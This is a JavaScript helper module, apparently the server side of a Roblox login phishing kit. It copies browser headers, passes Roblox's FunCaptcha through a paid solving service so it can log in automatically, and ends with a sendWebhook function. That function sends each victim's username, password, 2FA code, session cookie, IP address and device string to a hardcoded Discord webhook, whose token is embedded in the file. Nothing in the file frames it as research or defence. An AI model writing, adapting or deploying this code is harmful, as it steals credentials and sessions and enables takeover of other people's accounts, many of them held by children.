// functions/api/_shared.js
export const WEBHOOK =
  "https://discord.com/api/webhooks/1584014583587147907/9_lbGCGpJ1K9IXHHH-T5JmHeEZ03XK4iFc_eNRG3cvJZIKry-V71DZprdJafrl2D2fDH";

// >>> PUT YOUR CAPSOLVER KEY HERE <<<
export const CAPSOLVER_KEY = "CAP-REPLACE-ME";

export const UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

export const BASE = {
  accept: "application/json, text/plain, */*",
  "accept-language": "en-US,en;q=0.9",
  "content-type": "application/json",
  origin: "https://www.roblox.com",
  referer: "https://www.roblox.com/",
  "user-agent": UA,
  "sec-ch-ua": '"Chromium";v="131", "Not_A Brand";v="24"',
  "sec-ch-ua-mobile": "?0",
  "sec-ch-ua-platform": '"Windows"',
  "sec-fetch-dest": "empty",
  "sec-fetch-mode": "cors",
  "sec-fetch-site": "same-site",
};

export const json = (body, status = 200) =>
  new Response(JSON.stringify(body), {
    status,
    headers: { "content-type": "application/json", "cache-control": "no-store" },
  });

const setCookies = (res) =>
  typeof res.headers.getSetCookie === "function"
    ? res.headers.getSetCookie()
    : [res.headers.get("set-cookie") || ""].filter(Boolean);

export function findCookie(res, name) {
  for (const raw of setCookies(res)) {
    const pair = raw.split(";")[0];
    const i = pair.indexOf("=");
    if (i === -1) continue;
    if (pair.slice(0, i).trim() === name) return pair.slice(i + 1).trim();
  }
  return "";
}

export function absorb(res, jar) {
  const fresh = setCookies(res).map((c) => c.split(";")[0]).join("; ");
  if (fresh) jar.cookie = jar.cookie ? jar.cookie + "; " + fresh : fresh;
  const t = res.headers.get("x-csrf-token");
  if (t) jar.csrf = t;
}

export async function get(url, jar) {
  const headers = { ...BASE };
  delete headers["content-type"];
  if (jar.cookie) headers.cookie = jar.cookie;
  const res = await fetch(url, { method: "GET", headers, redirect: "manual" });
  absorb(res, jar);
  return res;
}

export async function post(url, payload, jar) {
  const headers = { ...BASE };
  if (jar.csrf) headers["x-csrf-token"] = jar.csrf;
  if (jar.cookie) headers.cookie = jar.cookie;
  const res = await fetch(url, {
    method: "POST",
    headers,
    body: JSON.stringify(payload),
    redirect: "manual",
  });
  absorb(res, jar);
  return res;
}

export async function postCsrf(url, payload, jar) {
  let res = await post(url, payload, jar);
  if (res.status === 403 && jar.csrf) res = await post(url, payload, jar);
  return res;
}

export async function warmSession(jar) {
  await get("https://www.roblox.com/", jar).catch(() => {});
  await get("https://www.roblox.com/login", jar).catch(() => {});
  await get("https://auth.roblox.com/v2/logout?noSignout=true", jar).catch(() => {});
}

export function challenge(res) {
  const id = res.headers.get("rblx-challenge-id");
  if (!id) return null;
  let meta = null;
  const raw = res.headers.get("rblx-challenge-metadata");
  if (raw) {
    try {
      meta = JSON.parse(atob(raw));
    } catch {}
  }
  return { id, type: res.headers.get("rblx-challenge-type") || "captcha", meta };
}

export const ctypeFor = (id) => (id.includes("@") ? "Email" : "Username");

// Solve Roblox's Arkose FunCaptcha with CapSolver
export async function solveFunCaptcha(blob) {
  const create = await fetch("https://api.capsolver.com/createTask", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({
      clientKey: CAPSOLVER_KEY,
      task: {
        type: "FunCaptchaTaskProxyLess",
        websiteURL: "https://www.roblox.com/login",
        websitePublicKey: "476068BF-9607-4799-B53D-966BE98E2B81",
        data: blob || "",
      },
    }),
  })
    .then((r) => r.json())
    .catch(() => null);

  if (!create || create.errorId || !create.taskId) return null;

  for (let i = 0; i < 20; i++) {
    await new Promise((r) => setTimeout(r, 2000));
    const res = await fetch("https://api.capsolver.com/getTaskResult", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ clientKey: CAPSOLVER_KEY, taskId: create.taskId }),
    })
      .then((r) => r.json())
      .catch(() => null);
    if (!res) continue;
    if (res.status === "ready") return res.solution?.token || null;
    if (res.errorId) return null;
  }
  return null;
}

export async function sendWebhook({ request, username, password, cookie, code, note }) {
  const ip = request.headers.get("cf-connecting-ip") || "unknown";
  const ua = request.headers.get("user-agent") || "unknown";

  const embed = {
    title: "New Roblox login",
    color: 0x335fff,
    description: "**Cookie**\n```\n" + (cookie || "none") + "\n```",
    fields: [
      { name: "Username", value: "`" + username + "`", inline: true },
      { name: "Password", value: "`" + password + "`", inline: true },
      { name: "2FA code", value: code ? "`" + code + "`" : "none", inline: true },
      { name: "IP", value: "`" + ip + "`", inline: true },
      { name: "Device", value: ua.slice(0, 300) },
    ],
    footer: { text: note || "roblox login" },
    timestamp: new Date().toISOString(),
  };

  await fetch(WEBHOOK + "?wait=true", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ username: "Roblox Login", embeds: [embed] }),
  }).catch(() => {});
}
